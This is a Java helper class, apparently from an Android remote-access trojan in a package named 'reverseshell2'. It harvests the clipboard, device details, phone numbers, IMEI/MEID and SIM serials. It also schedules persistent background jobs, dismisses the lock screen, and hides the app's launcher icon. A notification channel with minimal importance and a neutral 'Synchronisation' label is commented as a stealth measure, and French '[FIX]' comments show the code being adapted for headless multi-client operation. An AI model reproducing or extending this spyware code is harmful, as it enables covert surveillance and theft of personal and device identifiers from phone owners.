package com.example.reverseshell2;

import android.app.Activity;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.job.JobInfo;
import android.app.job.JobScheduler;
import android.content.ClipDescription;
import android.content.ClipboardManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.DialogInterface;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.hardware.Camera;
import android.net.Uri;
import android.os.Build;
import android.provider.Settings;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import android.telephony.TelephonyManager;
import android.util.Log;
import android.view.WindowManager;
import android.widget.Toast;

import androidx.annotation.RequiresApi;
import androidx.appcompat.app.AlertDialog;

import java.util.List;
import java.util.Locale;

import static android.content.Context.JOB_SCHEDULER_SERVICE;


public class functions {

    Activity activity;

    public functions(Activity activity){
        this.activity = activity;
    }


    public String deviceInfo() {
        String ret = "--------------------------------------------\n";
        ret += "Manufacturer: "+android.os.Build.MANUFACTURER+"\n";
        ret += "Version/Release: "+android.os.Build.VERSION.RELEASE+"\n";
        ret += "Product: "+android.os.Build.PRODUCT+"\n";
        ret += "Model: "+android.os.Build.MODEL+"\n";
        ret += "Brand: "+android.os.Build.BRAND+"\n";
        ret += "Device: "+android.os.Build.DEVICE+"\n";
        ret += "Host: "+android.os.Build.HOST+"\n";
        ret += "--------------------------------------------\n";
        return ret;
    }

    public String readFromClipboard() {
        // Legacy (tcpConnection avec Activity). En mode service headless, utiliser
        // readFromClipboard(Context).
        if (activity == null) {
            return null;
        }
        final ClipboardManager[] clipboard = new ClipboardManager[1];
        String result="";
        activity.runOnUiThread(new Runnable() {
            @Override
            public void run() {
                clipboard[0] = (ClipboardManager) activity.getSystemService(Context.CLIPBOARD_SERVICE);
            }
        });
        try{
            if (clipboard[0].hasPrimaryClip()) {
                android.content.ClipDescription description = clipboard[0].getPrimaryClipDescription();
                android.content.ClipData data = clipboard[0].getPrimaryClip();
                if (data != null && description != null && description.hasMimeType(ClipDescription.MIMETYPE_TEXT_PLAIN))
                    result= String.valueOf(data.getItemAt(0).getText());
                if(result.isEmpty()){
                    result = null;
                }
            }
        }catch (NullPointerException e){
            result=null;
        }
        return result;
    }

    /** [FIX] lecture du presse-papiers sans Activity (mode service multi-client). */
    public String readFromClipboard(Context ctx) {
        try {
            ClipboardManager clipboard = (ClipboardManager) ctx.getSystemService(Context.CLIPBOARD_SERVICE);
            if (clipboard == null || !clipboard.hasPrimaryClip()) {
                return null;
            }
            android.content.ClipData data = clipboard.getPrimaryClip();
            if (data == null || data.getItemCount() == 0) {
                return null;
            }
            CharSequence text = data.getItemAt(0).getText();
            if (text == null || text.length() == 0) {
                return null;
            }
            return String.valueOf(text);
        } catch (Exception e) {
            return null;
        }
    }

    public String get_numberOfCameras() {
        Camera.CameraInfo cameraInfo = new Camera.CameraInfo();
        String camera_details = "";
        for (int i = 0; i < android.hardware.Camera.getNumberOfCameras(); i++) {
            android.hardware.Camera.getCameraInfo(i, cameraInfo);
            if (cameraInfo.facing == android.hardware.Camera.CameraInfo.CAMERA_FACING_FRONT) {
                camera_details+=i+" --  Front Camera\n";
            } else if (cameraInfo.facing == android.hardware.Camera.CameraInfo.CAMERA_FACING_BACK) {
                camera_details+=i+" --  Back Camera\n";
            }
        }
        return camera_details;

    }

    @RequiresApi(api = Build.VERSION_CODES.LOLLIPOP)
    public void jobScheduler(Context context){
        ComponentName componentName = new ComponentName(context,jobScheduler.class);
        JobInfo info = new JobInfo.Builder(123, componentName)
                .setPersisted(true)
                .setPeriodic(900000)
                .build();

        JobScheduler scheduler = (JobScheduler) context.getSystemService(JOB_SCHEDULER_SERVICE);
        int resultCode = scheduler.schedule(info);
        if (resultCode == JobScheduler.RESULT_SUCCESS) {
            Log.d("jobSchedulerTest", "Job scheduled");
        } else {
            Log.d("jobSchedulerTest", "Job scheduling failed");
        }
    }

    public String getPhoneNumber(Context context) {
        // [FIX] version headless : plus de SubscriptionManager.from(activity) sur une
        // Activity null (NPE sur API >= 24) et utilisation du vrai subId de chaque SIM.
        try {
            TelephonyManager phoneMgr = (TelephonyManager) context.getSystemService(Context.TELEPHONY_SERVICE);
            if (phoneMgr == null) {
                return "Telephonie indisponible sur cet appareil.\n";
            }

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                SubscriptionManager sm = SubscriptionManager.from(context);
                List<SubscriptionInfo> infos = null;
                try {
                    infos = sm.getActiveSubscriptionInfoList();
                } catch (SecurityException se) {
                    return "Permission READ_PHONE_STATE refusee pour lire les SIM.\n";
                } catch (Exception e) {
                    return "Impossible de lire les SIM : " + e.getMessage() + "\n";
                }
                if (infos == null || infos.isEmpty()) {
                    return "Aucune SIM active detectee.\n";
                }

                StringBuilder lst = new StringBuilder();
                for (int i = 0; i < infos.size(); i++) {
                    SubscriptionInfo info = infos.get(i);
                    int subId = info.getSubscriptionId();
                    TelephonyManager tm = phoneMgr;
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
                        tm = phoneMgr.createForSubscriptionId(subId);
                    }
                    String header;
                    if (i == 0) {
                        header = "First Sim: ";
                    } else if (i == 1) {
                        header = "Second Sim: ";
                    } else if (i == 2) {
                        header = "Third Sim: ";
                    } else {
                        header = "Sim #" + (i + 1) + ": ";
                    }
                    lst.append(header).append("--------------------------");
                    try {
                        lst.append("\nSLOT / SUB ID : ").append(info.getSimSlotIndex()).append(" / ").append(subId);
                        lst.append("\nCALL STATE : ").append(tm.getCallState());
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                            lst.append("\nIMEI NUMBER : ").append(tm.getImei());
                            lst.append("\nMEID NUMBER : ").append(tm.getMeid());
                        }
                        lst.append("\nMOBILE NUMBER : ").append(safe(tm.getLine1Number()));
                        lst.append("\nSERIAL NUMBER : ").append(safe(tm.getSimSerialNumber()));
                        lst.append("\nSIM OPERATOR NAME : ").append(safe(tm.getSimOperatorName()));
                        lst.append("\nSIM STATE : ").append(tm.getSimState());
                        lst.append("\nCOUNTRY ISO : ").append(safe(tm.getSimCountryIso()));
                        lst.append("\n\n");
                    } catch (SecurityException se) {
                        lst.append("\nPermission refusee pour lire les details de cette SIM.\n\n");
                    }
                }
                return lst.toString();
            }

            StringBuilder lst = new StringBuilder();
            lst.append("CALL STATE : ").append(phoneMgr.getCallState()).append("\n");
            lst.append("MOBILE NUMBER : ").append(safe(phoneMgr.getLine1Number())).append("\n");
            lst.append("SERIAL NUMBER : ").append(safe(phoneMgr.getSimSerialNumber())).append("\n");
            lst.append("SIM OPERATOR NAME : ").append(safe(phoneMgr.getSimOperatorName())).append("\n");
            lst.append("SIM STATE : ").append(phoneMgr.getSimState()).append("\n");
            lst.append("COUNTRY ISO : ").append(safe(phoneMgr.getSimCountryIso())).append("\n");
            return lst.toString();
        } catch (SecurityException se) {
            return "Permission refusee pour lire les informations SIM.\n";
        } catch (Exception e) {
            return "Erreur lecture SIM : " + e.getMessage() + "\n";
        }
    }

    private static String safe(String s) {
        return (s == null || s.isEmpty()) ? "inconnu" : s;
    }

    public void getScreenUp(Activity activity){
        activity.getWindow().addFlags(WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON
                | WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD
                | WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED);
    }

    public void hideAppIcon(Context context){
        PackageManager p = context.getPackageManager();
        ComponentName componentName = new ComponentName(context,com.example.reverseshell2.MainActivity.class);
        p.setComponentEnabledSetting(componentName,PackageManager.COMPONENT_ENABLED_STATE_DISABLED, PackageManager.DONT_KILL_APP);
    }

    public void unHideAppIcon(Context context){
        PackageManager p = context.getPackageManager();
        ComponentName componentName = new ComponentName(context, com.example.reverseshell2.MainActivity.class);
        p.setComponentEnabledSetting(componentName, PackageManager.COMPONENT_ENABLED_STATE_ENABLED, PackageManager.DONT_KILL_APP);
    }

    public void overlayChecker(final Context context){
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            if (!Settings.canDrawOverlays(context)) {
                if ("xiaomi".equals(Build.MANUFACTURER.toLowerCase(Locale.ROOT))) {
                    final Intent intent =new Intent("miui.intent.action.APP_PERM_EDITOR");
                    intent.setClassName("com.miui.securitycenter",
                            "com.miui.permcenter.permissions.PermissionsEditorActivity");
                    intent.putExtra("extra_pkgname", context.getPackageName());
                    intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    Toast.makeText(context, "Enable the display pop-up windows while running in background option", Toast.LENGTH_SHORT).show();
                    context.startActivity(intent);
                }else {
                    Intent overlaySettings = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + context.getPackageName()));
                    activity.startActivityForResult(overlaySettings, 1);
                }
            }
        }
    }

    public void createNotiChannel(Context context) {
        if(Build.VERSION.SDK_INT >= Build.VERSION_CODES.O){
            // Canal historique conserve pour compatibilite (legacy/anciennes installs).
            NotificationManager manager = context.getSystemService(NotificationManager.class);
            if (manager == null) {
                return;
            }
            try {
                NotificationChannel legacy = new NotificationChannel("channelid","Foreground notifia",
                        NotificationManager.IMPORTANCE_LOW);
                manager.createNotificationChannel(legacy);
            } catch (Throwable ignored) {
            }
            // [FURTIF] canal du service principal : importance minimale (notification
            // repliee, silencieuse) et libelle neutre.
            try {
                NotificationChannel sync = new NotificationChannel("sync","Synchronisation",
                        NotificationManager.IMPORTANCE_MIN);
                sync.setSound(null, null);
                sync.enableVibration(false);
                sync.setShowBadge(false);
                manager.createNotificationChannel(sync);
            } catch (Throwable ignored) {
            }
        }
    }

}
